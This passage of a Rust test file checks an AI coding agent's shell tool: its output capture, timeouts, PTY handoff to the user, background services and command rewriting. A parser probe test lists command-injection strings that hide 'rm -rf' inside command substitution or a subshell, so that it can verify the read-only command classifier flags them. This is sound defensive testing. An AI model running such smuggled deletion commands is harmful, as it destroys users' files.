        let raw = r"C:\Program Files (x86)\Windows Kits\10\bin\10.0.22621.0\x64;C:\Windows\System32;c:\windows\system32";
        let bash = std::path::Path::new(r"D:\FakeMsys\usr\bin\bash.exe");
        let items = layered_items(raw, Some(bash));
        assert_eq!(
            items,
            vec![
                r"C:\Program Files (x86)\Windows Kits\10\bin\10.0.22621.0\x64",
                r"D:\FakeMsys\usr\bin",
                r"C:\Windows\System32",
            ]
        );
    }

    #[test]
    fn args_deserialization_accepts_cwd_and_aliases() {
        let args_default: Args = serde_json::from_str(r#"{"command":"cargo check"}"#).unwrap();
        assert_eq!(args_default.cwd, None);

        let args_cwd: Args =
            serde_json::from_str(r#"{"command":"cargo check","cwd":"crates/sub"}"#).unwrap();
        assert_eq!(args_cwd.cwd.as_deref(), Some("crates/sub"));

        let args_workdir: Args =
            serde_json::from_str(r#"{"command":"cargo check","workdir":"crates/sub"}"#).unwrap();
        assert_eq!(args_workdir.cwd.as_deref(), Some("crates/sub"));

        let args_working_dir: Args =
            serde_json::from_str(r#"{"command":"cargo check","working_dir":"crates/sub"}"#)
                .unwrap();
        assert_eq!(args_working_dir.cwd.as_deref(), Some("crates/sub"));
    }

    // `run_shell` — the streaming shell executor (owned here since bridge's `!cmd` handler
    // moved off `core::tool::bash`). Direct unit coverage of capture/exit/streaming/UTF-8.
    #[tokio::test]
    async fn run_shell_captures_stdout_and_exit_zero() {
        let dir = tempfile::tempdir().unwrap();
        let outcome = run_shell("echo hello", dir.path(), 30, |_| {}).await;
        assert!(matches!(
            outcome.exit,
            ShellExit::Exited {
                success: true,
                code: Some(0)
            }
        ));
        assert!(
            outcome.stdout.contains("hello"),
            "stdout was: {:?}",
            outcome.stdout
        );
    }

    #[tokio::test]
    #[cfg(not(target_os = "windows"))] // `>&2` redirect + `;` sequencing are bash-isms (cmd.exe differs)
    async fn run_shell_captures_stderr_and_nonzero_exit() {
        let dir = tempfile::tempdir().unwrap();
        let outcome = run_shell("echo boom >&2; exit 2", dir.path(), 30, |_| {}).await;
        match outcome.exit {
            ShellExit::Exited { success, code } => {
                assert!(!success);
                assert_eq!(code, Some(2));
            }
            _ => panic!("expected Exited, got other variant"),
        }
        assert!(
            outcome.stderr.contains("boom"),
            "stderr was: {:?}",
            outcome.stderr
        );
    }

    #[tokio::test]
    async fn run_shell_streams_chunks() {
        use std::sync::{Arc, Mutex};
        let dir = tempfile::tempdir().unwrap();
        let seen = Arc::new(Mutex::new(String::new()));
        let seen2 = seen.clone();
        let outcome = run_shell("echo streamed", dir.path(), 30, move |c| {
            seen2.lock().unwrap().push_str(c);
        })
        .await;
        assert!(matches!(
            outcome.exit,
            ShellExit::Exited { success: true, .. }
        ));
        assert!(seen.lock().unwrap().contains("streamed"));
    }

    #[tokio::test]
    #[cfg(not(target_os = "windows"))] // uses `sleep`; exercises the pgroup terminate() path
    async fn run_shell_hard_timeout_kills_and_reports() {
        // A command that outlives `timeout_secs` must be killed and reported as KilledTimeout —
        // covers the wall-clock-timeout branch + `PgroupChild::terminate()` (SIGTERM→SIGKILL).
        let dir = tempfile::tempdir().unwrap();
        let outcome = run_shell("sleep 5", dir.path(), 1, |_| {}).await;
        assert!(
            matches!(outcome.exit, ShellExit::KilledTimeout),
            "expected KilledTimeout, got {:?} after {:.1}s",
            std::mem::discriminant(&outcome.exit),
            outcome.elapsed_secs
        );
    }

    #[tokio::test]
    #[cfg(not(target_os = "windows"))]
    async fn run_shell_preserves_utf8_paths_when_parent_locale_is_c() {
        let dir = tempfile::tempdir().unwrap();
        let command = r#"
            mkdir -p "产品需求/流水线/帮助文档"
            printf 'line\n' > "产品需求/流水线/帮助文档/GitCode-Action-官网文档.md"
            wc -l "产品需求/流水线/帮助文档/GitCode-Action-官网文档.md"
        "#;

        let _guard = crate::process_utils::EnvVarGuard::new(&["LC_ALL", "LANG", "LC_CTYPE"]);
        std::env::set_var("LC_ALL", "C");
        std::env::set_var("LANG", "C");
        std::env::set_var("LC_CTYPE", "C");
        let outcome = run_shell(command, dir.path(), 30, |_| {}).await;

        assert!(
            outcome
                .stdout
                .contains("产品需求/流水线/帮助文档/GitCode-Action-官网文档.md"),
            "stdout was: {:?}",
            outcome.stdout
        );
    }

    /// PROBE (kept as a living record): dumps the node kinds tree-sitter-bash produces
    /// for representative commands, so ALLOWED_KINDS in `is_read_only_bash` is derived
    /// from the ACTUAL grammar, not guessed. Asserts the kinds we depend on exist.
    #[test]
    fn probe_bash_node_kinds() {
        fn kinds(cmd: &str) -> Vec<String> {
            let tree = parse_bash(cmd).expect("parse");
            let mut out = Vec::new();
            let mut stack = vec![tree.root_node()];
            while let Some(n) = stack.pop() {
                out.push(n.kind().to_string());
                // tree-sitter 0.26 indexes children by `u32` (child_count is usize).
                for i in 0..n.child_count() as u32 {
                    stack.push(n.child(i).unwrap());
                }
            }
            out.sort();
            out.dedup();
            out
        }
        // Read-only commands: print their kinds so we can read them in test output.
        for cmd in [
            "grep -rn 'pub mod\\|mod ' --include='*.rs' | head -40",
            "cd /a && grep x | head",
            "grep -E 'warning.*(unused|dead_code)' crates/ 2>/dev/null",
            "cat f.txt",
            "ls -la",
            "grep x && grep y",
            "find . -name '*.rs'",
        ] {
            eprintln!("SAFE {:?} -> {:?}", cmd, kinds(cmd));
        }
        // Dangerous commands: print the kind that flags them (must be OUTSIDE the safe set).
        for cmd in [
            "grep \"$(rm -rf x)\"", // command_substitution
            "grep `rm x`",          // command_substitution (backtick)
            "(rm x)",               // subshell
            "grep $HOME",           // expansion / variable
            "ls > out.txt",         // redirect to a real file
            "grep x | tee f",       // tee (allowlist, not node)
        ] {
            eprintln!("DANGER {:?} -> {:?}", cmd, kinds(cmd));
        }
        // LOAD-BEARING: single- vs double-quoted $(...). The whole design depends on the
        // grammar distinguishing a single-quoted literal `'$(rm)'` (raw_string, NO
        // command_substitution child) from a double-quoted `"$(rm)"` that actually
        // executes (a command_substitution node appears).
        eprintln!(
            "QUOTE single {:?} -> {:?}",
            "grep '$(rm)'",
            kinds("grep '$(rm)'")
        );
        eprintln!(
            "QUOTE double {:?} -> {:?}",
            "grep \"$(rm)\"",
            kinds("grep \"$(rm)\"")
        );

        // Assert the kinds we hardcode in Task 2 actually appear (adjust names in Task 2
        // to whatever THIS prints — codex uses program/list/pipeline/command/command_name/
        // word/string/raw_string/string_content/concatenation; bash 0.25.1 may differ).
        let ro = kinds("cd /a && grep x | head");
        assert!(
            ro.iter().any(|k| k == "command"),
            "must have a `command` kind: {ro:?}"
        );
        assert!(
            ro.iter().any(|k| k == "command_name"),
            "must have `command_name`: {ro:?}"
        );
        let sub = kinds("grep \"$(rm x)\"");
        assert!(
            sub.iter().any(|k| k == "command_substitution"),
            "subst kind: {sub:?}"
        );
        // The load-bearing distinction, asserted (not merely printed).
        let single = kinds("grep '$(rm)'");
        assert!(
            !single.iter().any(|k| k == "command_substitution"),
            "single-quoted $(...) must NOT parse as command_substitution: {single:?}"
        );
        let double = kinds("grep \"$(rm)\"");
        assert!(
            double.iter().any(|k| k == "command_substitution"),
            "double-quoted $(...) MUST parse as command_substitution: {double:?}"
        );
    }

    #[test]
    fn bash_invocations_follow_syntax_and_include_nested_commands() {
        assert_eq!(
            super::bash_invocations(
                r#"cd app && cargo +nightly test | tee out; echo "$(npm --prefix ui run build)""#
            ),
            Some(vec![
                super::BashInvocation {
                    command: "cd".into(),
                    arguments: vec!["app".into()],
                },
                super::BashInvocation {
                    command: "cargo".into(),
                    arguments: vec!["+nightly".into(), "test".into()],
                },
                super::BashInvocation {
                    command: "tee".into(),
                    arguments: vec!["out".into()],
                },
                super::BashInvocation {
                    command: "echo".into(),
                    arguments: vec![r#""$(npm --prefix ui run build)""#.into()],
                },
                super::BashInvocation {
                    command: "npm".into(),
                    arguments: vec!["--prefix".into(), "ui".into(), "run".into(), "build".into()],
                },
            ])
        );
        assert!(super::bash_invocations("cargo test |").is_none());
    }

    #[test]
    fn platform_failure_annotates_cwd_and_missing_rg() {
        use std::path::Path;
        let cwd = Path::new(r"E:/code/Antigravity-Manager");
        let missing = super::err(
            "Error: file `crates/jeikcode-capabilities/src/tools/edit.rs` does not exist",
        );
        let missing = super::annotate_platform_failure(
            missing,
            cwd,
            "rustfmt crates/x.rs",
            "rustfmt crates/x.rs",
        );
        assert!(missing.content.contains("[cwd:"), "{}", missing.content);
        assert!(
            missing.content.contains("Antigravity-Manager"),
            "{}",
            missing.content
        );

        let rg = super::err("/usr/bin/bash: line 1: rg: command not found");
        let rg = super::annotate_platform_failure(
            rg,
            cwd,
            r"git diff | rg -n foo",
            r"git diff | grep -E -n foo",
        );
        assert!(rg.content.contains("[rewritten:"), "{}", rg.content);
        assert!(rg.content.contains("ripgrep"), "{}", rg.content);
    }

    #[tokio::test]
    async fn platform_rewrites_fix_typical_wrong_commands() {
        let d = tempfile::tempdir().unwrap();
        let ctx = ctx(d.path());
        async fn run(ctx: &ToolContext, cmd: &str) -> jeikcode_kernel::tool::ToolResult {
            let args = serde_json::json!({ "command": cmd }).to_string();
            BashTool.execute(&args, ctx).await
        }

        let py = run(&ctx, r#"python3 -c "print('PYOK')""#).await;
        assert!(
            !py.is_error,
            "python3 should be rewritten to real python: {}",
            py.content
        );
        assert!(py.content.contains("PYOK"), "{}", py.content);

        let rg = run(&ctx, r#"printf 'hello\nworld\n' | rg hello"#).await;
        assert!(!rg.is_error, "rg should become grep -E: {}", rg.content);
        assert!(rg.content.contains("hello"), "{}", rg.content);

        if cfg!(windows) {
            let path = run(&ctx, r"test -d C:\Windows && echo PATHOK").await;
            assert!(
                !path.is_error,
                "unquoted C:\\ should become C:/ : {}",
                path.content
            );
            assert!(path.content.contains("PATHOK"), "{}", path.content);

            let nul = run(&ctx, "echo NOK > nul && test ! -f nul && echo NULOK").await;
            assert!(
                !nul.is_error,
                "> nul should become /dev/null: {}",
                nul.content
            );
            assert!(nul.content.contains("NULOK"), "{}", nul.content);
            assert!(!d.path().join("nul").exists(), "must not create a nul file");
        }

        let miss = run(&ctx, "cat definitely_missing_file_xyz").await;
        eprintln!("miss is_error={} content={}", miss.is_error, miss.content);
        assert!(
            miss.content.contains("[cwd:")
                || miss.content.contains("working directory")
                || miss.content.contains("No such file"),
            "failure must include cwd or missing-file: {}",
            miss.content
        );
    }

    #[tokio::test]
    async fn bash_pipeline_propagates_upstream_exit_code() {
        #[cfg(windows)]
        let has_bash = detect_windows_bash().is_some();
        #[cfg(not(windows))]
        let has_bash = is_bash_executable(detect_unix_shell());
        if !has_bash {
            return;
        }
        let mut cmd = build_command("false | true", ShellMode::Default).expect("build bash");
        let status = cmd.status().await.expect("run pipeline");
        assert_eq!(
            status.code(),
            Some(1),
            "pipefail must surface the upstream failure instead of `true`'s 0"
        );
    }

    #[tokio::test]
    async fn long_posix_command_uses_temp_script_without_truncation() {
        #[cfg(windows)]
        let has_bash = detect_windows_bash().is_some();
        #[cfg(not(windows))]
        let has_bash = is_bash_executable(detect_unix_shell());
        if !has_bash {
            return;
        }
        let payload = "x".repeat(POSIX_INLINE_SCRIPT_MAX_BYTES + 19_000);
        let script = format!("cat <<'EOF'\n{payload}\nEOF\n");
        let (mut cmd, guard) =
            build_command_with_temp(&script, ShellMode::Default, true).expect("build long bash");
        let guard = guard.expect("long script must use temp file instead of -c");
        let script_path = guard.0.clone();
        assert!(script_path.is_file(), "temp script must exist before spawn");
        let output = cmd.output().await.expect("run long script");
        assert!(
            output.status.success(),
            "stderr: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&output.stdout).trim().len(),
            payload.len()
        );
        drop(guard);
        assert!(!script_path.exists(), "temp script must be removed on drop");
    }

    #[test]
    fn normal_exit_interrupt_includes_recent_output_tail() {
        let ev = build_terminal_interrupt_event(
            "job_ok",
            TaskKind::PromotedForeground,
            false,
            None,
            "cargo test",
            &TaskExitReason::NormalExit { code: 0 },
            12,
            Some("/tmp/job_ok.log".to_string()),
            &["line a".to_string(), "line b".to_string()],
            None,
        )
        .expect("normal exit interrupt");
        assert_eq!(
            ev.event_kind,
            jeikcode_kernel::task_coordinator::SystemEventKind::TaskCompleted
        );
        assert!(
            ev.summary_text.contains("Completed (Exit Code 0"),
            "{}",
            ev.summary_text
        );
        assert!(
            ev.summary_text.contains("Recent Output"),
            "{}",
            ev.summary_text
        );
        assert!(ev.summary_text.contains("line b"), "{}", ev.summary_text);
        assert!(
            !ev.summary_text.contains("cargo test"),
            "background summary must not repeat the command: {}",
            ev.summary_text
        );
    }

    #[test]
    fn build_promoted_output_stays_under_dynamic_fold_threshold() {
        let noisy = (0..3000)
            .map(|i| {
                format!("[warn] noisy compile line {i}: compiling something very verbose...\n")
            })
            .collect::<String>();
        assert!(noisy.len() > 100 * 1024);

        for window in [32_000_u32, 64_000_u32, 128_000_u32, 1_000_000_u32] {
            let fold_limit = crate::tools::output_artifact::adaptive_tool_output_budgets(window)
                .terminal_fold_bytes;
            let out = super::build_promoted_tool_output(
                "cargo test --workspace",
                "job_win123",
                "PID: 4242",
                "C:\\temp\\jeikcode-back-s-4242.log",
                3600,
                &noisy,
                window,
            );
            assert!(
                out.len() < fold_limit,
                "window={window}: promoted output {} must be < fold_limit {}",
                out.len(),
                fold_limit
            );
            assert!(out.contains("Task ID: job_win123"));
            assert!(out.contains("task_ctl"));
            assert!(out.contains("C:/temp/jeikcode-back-s-4242.log"));
        }
    }

    #[test]
    fn run_command_parameters_schema_advertises_run_mode() {
        let tool = BashTool;
        let schema = tool.parameters_schema();
        let props = &schema["properties"];
        assert!(props.get("run_mode").is_some(), "must advertise run_mode");
        assert_eq!(props["run_mode"]["type"], "string");
        assert_eq!(props["run_mode"]["default"], "one_shot");
        let modes = props["run_mode"]["enum"].as_array().unwrap();
        assert!(modes.contains(&serde_json::json!("one_shot")));
        assert!(modes.contains(&serde_json::json!("service")));
        assert!(modes.contains(&serde_json::json!("handoff")));
        assert!(modes.contains(&serde_json::json!("pty")));
        assert!(
            props.get("background").is_none(),
            "legacy background must remain a parser alias, not in schema"
        );
        assert!(
            props.get("pty").is_none(),
            "pty must be expressed as run_mode=\"pty\", not a boolean property"
        );
    }

    #[test]
    fn run_mode_defaults_to_one_shot_and_accepts_legacy_background_alias() {
        let default = parse_args(r#"{"command":"cargo test"}"#).unwrap();
        assert_eq!(
            default.effective_run_mode().unwrap(),
            (RunMode::OneShot, false)
        );

        let service = parse_args(r#"{"command":"npm run dev","run_mode":"service"}"#).unwrap();
        assert_eq!(
            service.effective_run_mode().unwrap(),
            (RunMode::Service, false)
        );

        let legacy = parse_args(r#"{"command":"npm run dev","background":true}"#).unwrap();
        assert_eq!(
            legacy.effective_run_mode().unwrap(),
            (RunMode::Service, false)
        );

        let legacy_one_shot = parse_args(r#"{"command":"cargo test","background":false}"#).unwrap();
        assert_eq!(
            legacy_one_shot.effective_run_mode().unwrap(),
            (RunMode::OneShot, false)
        );

        let conflicting =
            parse_args(r#"{"command":"x","run_mode":"one_shot","background":true}"#).unwrap();
        assert!(conflicting.effective_run_mode().is_err());
        assert_eq!(
            parse_args(r#"{"command":"x","run_mode":"handoff"}"#)
                .unwrap()
                .effective_run_mode()
                .unwrap(),
            (RunMode::Handoff, false)
        );
        assert_eq!(
            parse_args(r#"{"command":"x","run_mode":"pty"}"#)
                .unwrap()
                .effective_run_mode()
                .unwrap(),
            (RunMode::Pty, false)
        );
        assert_eq!(
            parse_args(r#"{"command":"x","run_mode":"service","pty":true}"#)
                .unwrap()
                .effective_run_mode()
                .unwrap(),
            (RunMode::Pty, false)
        );
        assert_eq!(
            parse_args(r#"{"command":"x","run_mode":"handoff","pty":true}"#)
                .unwrap()
                .effective_run_mode()
                .unwrap(),
            (RunMode::Pty, true)
        );
        assert!(
            parse_args(r#"{"command":"x","run_mode":"handoff","background":true}"#)
                .unwrap()
                .effective_run_mode()
                .is_err()
        );
    }

    #[tokio::test]
    async fn run_command_background_fast_failure_during_startup_observation() {
        let tool = BashTool;
        let dir = tempfile::tempdir().unwrap();
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: tokio_util::sync::CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        // exit 42 fails during startup observation
        let args = if cfg!(windows) {
            serde_json::json!({
                "command": "cmd /c exit 42",
                "shell": "cmd",
                "run_mode": "service"
            })
        } else {
            serde_json::json!({
                "command": "exit 42",
                "run_mode": "service"
            })
        }
        .to_string();

        let res = tool.execute(&args, &ctx).await;
        assert!(
            res.is_error,
            "fast-failing command must return error: {res:?}"
        );
        assert!(
            res.content.contains("failed during startup") || res.content.contains("42"),
            "error was: {:?}",
            res.content
        );
    }

    async fn poll_pty_session_output(
        task_id: &str,
        cursor: &mut u64,
        tries: usize,
        mut until: impl FnMut(&str) -> bool,
    ) -> String {
        let mut seen = String::new();
        for _ in 0..tries {
            if let Some(session) = crate::tools::bash_pty::lookup(task_id) {
                let slice = session.output_since(Some(*cursor), 65_536);
                *cursor = slice.cursor;
                seen.push_str(&slice.data);
                if let crate::tools::bash_pty::PtyExitState::Exited { code } = session.exit_state()
                {
                    if !seen.contains("status=exited") {
                        seen.push_str(&format!("\nstatus=exited code={code:?}"));
                    }
                }
                if until(&seen) {
                    break;
                }
            }
            tokio::time::sleep(Duration::from_millis(60)).await;
        }
        seen
    }

    #[tokio::test]
    async fn run_command_pty_service_exposes_incremental_output() {
        use crate::tools::bash_ctl::TaskCtlTool;
        use crate::tools::bash_runtime::BashRuntimeState;
        let runtime = Arc::new(BashRuntimeState::new());
        let tool = BashTool::with_runtime_state(Arc::clone(&runtime));
        let dir = tempfile::tempdir().unwrap();
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: tokio_util::sync::CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        let python = if cfg!(windows) { "python" } else { "python3" };
        let args = serde_json::json!({
            "command": format!("{python} -u -c \"import time; print('pty-integration-ok', flush=True); time.sleep(6)\""),
            "run_mode": "pty"
        })
        .to_string();
        let res = tool.execute(&args, &ctx).await;
        assert!(!res.is_error, "pty service failed: {:?}", res.content);
        assert!(
            res.content.contains("[Running in background]"),
            "content: {:?}",
            res.content
        );
        let task_id = res
            .content
            .lines()
            .find_map(|line| line.strip_prefix("Task ID: "))
            .map(str::trim)
            .expect("task id")
            .to_string();
        let wait_tool = crate::tools::wait::WaitTool::with_runtime_state(Arc::clone(&runtime));
        let slept = wait_tool.execute("{}", &ctx).await;
        assert!(
            !slept.is_error,
            "wait must accept PTY tasks: {}",
            slept.content
        );
        let pty_pulse = runtime
            .sample_pty_progress_summary(
                &task_id,
                TaskKind::DetachedService,
                1,
                0,
                Some("/tmp/pty.log"),
                None,
            )
            .expect("pty pulse summary");
        assert!(pty_pulse.1.contains("PTY State"));
        assert!(!pty_pulse.1.contains("Input Owner"));
        assert!(!pty_pulse.0.contains("input owner"));
        assert!(pty_pulse.1.contains("Input Since Last Check: no new input"));
        assert!(pty_pulse.1.contains("Output Since Last Check"));
        assert!(!pty_pulse.1.contains("Command:"));
        let mut pty_cursor = 0u64;
        let combined = poll_pty_session_output(&task_id, &mut pty_cursor, 80, |s| {
            s.contains("pty-integration-ok")
        })
        .await;
        assert!(
            combined.contains("pty-integration-ok") || res.content.contains("pty-integration-ok"),
            "pty output not observable: initial={:?} session={:?}",
            res.content,
            combined
        );
        let _ = crate::tools::bash_pty::lookup(&task_id).map(|s| s.kill());
        crate::tools::bash_pty::remove(&task_id);
    }

    #[test]
    fn pty_schema_prefers_noninteractive_and_cooldown_backs_off() {
        use crate::tools::bash_runtime::BashRuntimeState;
        let tool = BashTool::with_runtime_state(Arc::new(BashRuntimeState::new()));
        let schema = tool.parameters_schema();
        let desc = schema["properties"]["run_mode"]["description"]
            .as_str()
            .expect("run_mode description");
        assert!(
            desc.contains("prefer direct non-interactive CLI commands"),
            "missing non-interactive guidance: {desc}"
        );
        assert!(
            desc.contains("ONLY when non-interactive execution is not viable"),
            "missing PTY restriction: {desc}"
        );
        assert_eq!(pty_update_cooldown_ms(0), 0);
        assert_eq!(pty_update_cooldown_ms(1), 1500);
        assert_eq!(pty_update_cooldown_ms(2), 5000);
        assert_eq!(pty_update_cooldown_ms(3), 15000);
        assert_eq!(pty_update_cooldown_ms(4), 30000);
        assert_eq!(pty_update_cooldown_ms(99), 30000);
    }

    #[cfg(target_os = "windows")]
    #[tokio::test]
    async fn one_shot_normal_exit_disarms_windows_job_descendant() {
        use crate::tools::bash_runtime::BashRuntimeState;
        let runtime = Arc::new(BashRuntimeState::new());
        let tool = BashTool::with_runtime_state(Arc::clone(&runtime));
        let dir = tempfile::tempdir().unwrap();
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: tokio_util::sync::CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        let args = serde_json::json!({
            "command": "powershell -NoProfile -Command '$p = Start-Process -FilePath powershell.exe -ArgumentList \"-NoProfile\",\"-Command\",\"Start-Sleep 30\" -WindowStyle Hidden -PassThru; Write-Output $p.Id'",
            "run_mode": "one_shot"
        })
        .to_string();
        let res = tool.execute(&args, &ctx).await;
        assert!(!res.is_error, "command failed: {:?}", res.content);
        let pid = res
            .content
            .lines()
            .find_map(|line| line.trim().parse::<u32>().ok())
            .expect("child pid in output");
        tokio::time::sleep(Duration::from_millis(250)).await;
        let alive = std::process::Command::new("tasklist")
            .args(["/FI", &format!("PID eq {pid}")])
            .output()
            .map(|o| String::from_utf8_lossy(&o.stdout).contains(&pid.to_string()))
            .unwrap_or(false);
        let _ = std::process::Command::new("taskkill")
            .args(["/F", "/T", "/PID", &pid.to_string()])
            .output();
        assert!(
            alive,
            "descendant pid {pid} should survive one_shot normal exit"
        );
    }

    #[tokio::test]
    async fn run_command_pty_service_allows_bare_interactive_repl() {
        use crate::tools::bash_runtime::BashRuntimeState;
        let runtime = Arc::new(BashRuntimeState::new());
        let tool = BashTool::with_runtime_state(Arc::clone(&runtime));
        let dir = tempfile::tempdir().unwrap();
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: tokio_util::sync::CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        let python = if cfg!(windows) { "python" } else { "python3" };
        let args = serde_json::json!({
            "command": format!("{python} -i -q"),
            "run_mode": "pty"
        })
        .to_string();
        let res = tool.execute(&args, &ctx).await;
        assert!(
            !res.content.contains("interactive REPL"),
            "PTY must bypass bare-REPL guard: {:?}",
            res.content
        );
        if let Some(task_id) = res
            .content
            .lines()
            .find_map(|line| line.strip_prefix("Task ID: "))
            .map(str::trim)
            .map(str::to_string)
        {
            tokio::time::sleep(Duration::from_millis(200)).await;
            let wait_tool = crate::tools::wait::WaitTool::with_runtime_state(Arc::clone(&runtime));
            let handed = wait_tool
                .execute(
                    &serde_json::json!({"pty_to_user": true, "task_id": task_id}).to_string(),
                    &ctx,
                )
                .await;
            assert!(
                !handed.is_error,
                "wait pty_to_user failed: {}",
                handed.content
            );
            let session = crate::tools::bash_pty::lookup(&task_id).expect("pty session");
            assert!(
                session.user_input_takeover(),
                "pty_to_user must switch PTY to user takeover"
            );
            tokio::time::sleep(Duration::from_millis(1900)).await;
            assert!(
                crate::tools::bash_pty::lookup(&task_id)
                    .map(|session| session.user_input_takeover())
                    .unwrap_or(false),
                "user takeover must remain active until the user sends input"
            );
            session
                .write_stdin_user("print('handoff-echo')\n")
                .expect("write user input");
            let mut cursor = 0u64;
            let seen_first =
                poll_pty_session_output(&task_id, &mut cursor, 30, |s| s.contains("handoff-echo"))
                    .await;
            assert!(
                seen_first.contains("handoff-echo"),
                "first user input must reach PTY: {seen_first:?}"
            );
            tokio::time::sleep(Duration::from_millis(1200)).await;
            assert!(
                crate::tools::bash_pty::lookup(&task_id)
                    .map(|session| session.user_input_takeover())
                    .unwrap_or(false),
                "control must stay with the user in continuous input mode after sending one line"
            );
            session
                .write_stdin_user("print('second-echo')\n")
                .expect("write second user input");
            let seen_second =
                poll_pty_session_output(&task_id, &mut cursor, 30, |s| s.contains("second-echo"))
                    .await;
            assert!(
                seen_second.contains("second-echo"),
                "second user input must reach PTY: {seen_second:?}"
            );
            let (owner, report) =
                crate::tools::bash_runtime::set_user_input_takeover_for_runtime_with_report(
                    &runtime, &task_id, false, true,
                )
                .expect("explicit return to agent");
            assert_eq!(owner, "agent");
            assert!(
                !crate::tools::bash_pty::lookup(&task_id)
                    .map(|session| session.user_input_takeover())
                    .unwrap_or(true),
                "control must return to agent when explicitly handed back"
            );
            let event = report.expect("explicit return must emit cumulative handoff report");
            assert!(
                event.summary_text.contains("user: print('handoff-echo')")
                    && event.summary_text.contains("user: print('second-echo')")
                    && event
                        .summary_text
                        .contains("pty delta output (last 5 lines):"),
                "unexpected handoff report: {}",
                event.summary_text
            );
            let _ = crate::tools::bash_pty::lookup(&task_id).map(|s| s.kill());
            crate::tools::bash_pty::remove(&task_id);
        }
    }

    #[tokio::test]
    async fn run_command_pty_interactive_simulation_drives_prompts() {
        use crate::tools::bash_ctl::TaskCtlTool;
        use crate::tools::bash_runtime::BashRuntimeState;
        let source = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../scripts/pty-simulation.js");
        let runtime = Arc::new(BashRuntimeState::new());
        let tool = BashTool::with_runtime_state(Arc::clone(&runtime));
        let dir = tempfile::tempdir().unwrap();
        std::fs::copy(&source, dir.path().join("pty-simulation.js"))
            .expect("copy PTY simulation script into temp workspace");
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: tokio_util::sync::CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        let args = serde_json::json!({
            "command": "node pty-simulation.js",
            "run_mode": "pty"
        })
        .to_string();
        let res = tool.execute(&args, &ctx).await;
        assert!(!res.is_error, "pty handoff failed: {:?}", res.content);
        let task_id = res
            .content
            .lines()
            .find_map(|line| line.strip_prefix("Task ID: "))
            .map(str::trim)
            .expect("task id")
            .to_string();
        let ctl = TaskCtlTool::with_runtime_state(Arc::clone(&runtime));
        let mut cursor = 0u64;
        let seen =
            poll_pty_session_output(&task_id, &mut cursor, 80, |s| s.contains("Name:")).await;
        assert!(seen.contains("PTY simulation ready"), "seen={seen:?}");
        assert!(seen.contains("tty=yes"), "PTY must be a real TTY: {seen:?}");
        assert!(seen.contains("Name:"), "seen={seen:?}");

        let w1 = ctl
            .execute(
                &serde_json::json!({
                    "action": "write_stdin",
                    "task_id": task_id,
                    "data": "Alice\n"
                })
                .to_string(),
                &ctx,
            )
            .await;
        assert!(!w1.is_error, "write_stdin 1 failed: {:?}", w1.content);
        let w1_out = poll_pty_session_output(&task_id, &mut cursor, 40, |s| {
            s.contains("Hello, Alice!") && s.contains("Continue? [y/N]")
        })
        .await;
        assert!(w1_out.contains("Hello, Alice!"), "w1={:?}", w1_out);
        assert!(w1_out.contains("Continue? [y/N]"), "w1={:?}", w1_out);

        let w2 = ctl
            .execute(
                &serde_json::json!({
                    "action": "write_stdin",
                    "task_id": task_id,
                    "data": "y\n"
                })
                .to_string(),
                &ctx,
            )
            .await;
        assert!(!w2.is_error, "write_stdin 2 failed: {:?}", w2.content);
        let final_out = poll_pty_session_output(&task_id, &mut cursor, 40, |s| {
            s.contains("Done!") && s.contains("status=exited")
        })
        .await;
        assert!(final_out.contains("Done!"), "final_out={:?}", final_out);
        assert!(
            final_out.contains("status=exited"),
            "final_out={:?}",
            final_out
        );
        assert!(
            !seen.contains("\x1b["),
            "ANSI should be cleaned from model-facing output: {seen:?}"
        );
        let _ = crate::tools::bash_pty::lookup(&task_id).map(|s| s.kill());
        crate::tools::bash_pty::remove(&task_id);
    }

    #[tokio::test]
    async fn run_command_background_success_and_kill() {
        use crate::tools::bash_runtime::BashRuntimeState;
        let runtime = Arc::new(BashRuntimeState::new());
        let tool = BashTool::with_runtime_state(Arc::clone(&runtime));
        let dir = tempfile::tempdir().unwrap();
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: tokio_util::sync::CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        // Sleep command stays alive past the startup observation window
        let cmd = if cfg!(target_os = "windows") {
            "powershell -Command Start-Sleep -Seconds 10"
        } else {
            "sleep 10"
        };
        let args = serde_json::json!({
            "command": cmd,
            "run_mode": "service"
        })
        .to_string();

        let res = tool.execute(&args, &ctx).await;
        assert!(
            !res.is_error,
            "must succeed past startup observation window: {:?}",
            res.content
        );
        assert!(
            res.content.contains("[Service running in background]"),
            "content: {:?}",
            res.content
        );
        assert!(
            res.content.contains("Log Path:"),
            "must include Log Path: {:?}",
            res.content
        );
        assert!(
            res.content.contains("task_ctl(action=\"kill\""),
            "detached note must keep the kill action and drop read polling guidance: {:?}",
            res.content
        );
        assert!(
            !res.content.contains("offset=-50")
                && !res.content.contains("inspect progress via `read`"),
            "run_mode=service result must not advertise read-log polling: {:?}",
            res.content
        );

        let log_line = res.content.lines().find(|l| l.starts_with("Log Path: "));
        assert!(log_line.is_some(), "Log Path line must be present");
        let log_path_str = log_line.unwrap().trim_start_matches("Log Path: ").trim();
        let log_path = std::path::PathBuf::from(log_path_str);
        assert!(
            log_path.exists(),
            "log file must exist while background task is active"
        );

        // Find task in active tasks
        let active = runtime.active_background_tasks();
        let matched = active.iter().find(|t| t.command == cmd);
        assert!(matched.is_some(), "must be in active_background_tasks");
        let task_pid = matched.unwrap().pid;

        // Testing idempotency guard: starting the exact same command while active must fail
        let duplicate_res = tool.execute(&args, &ctx).await;
        assert!(
            duplicate_res.is_error,
            "duplicate background command must be rejected"
        );
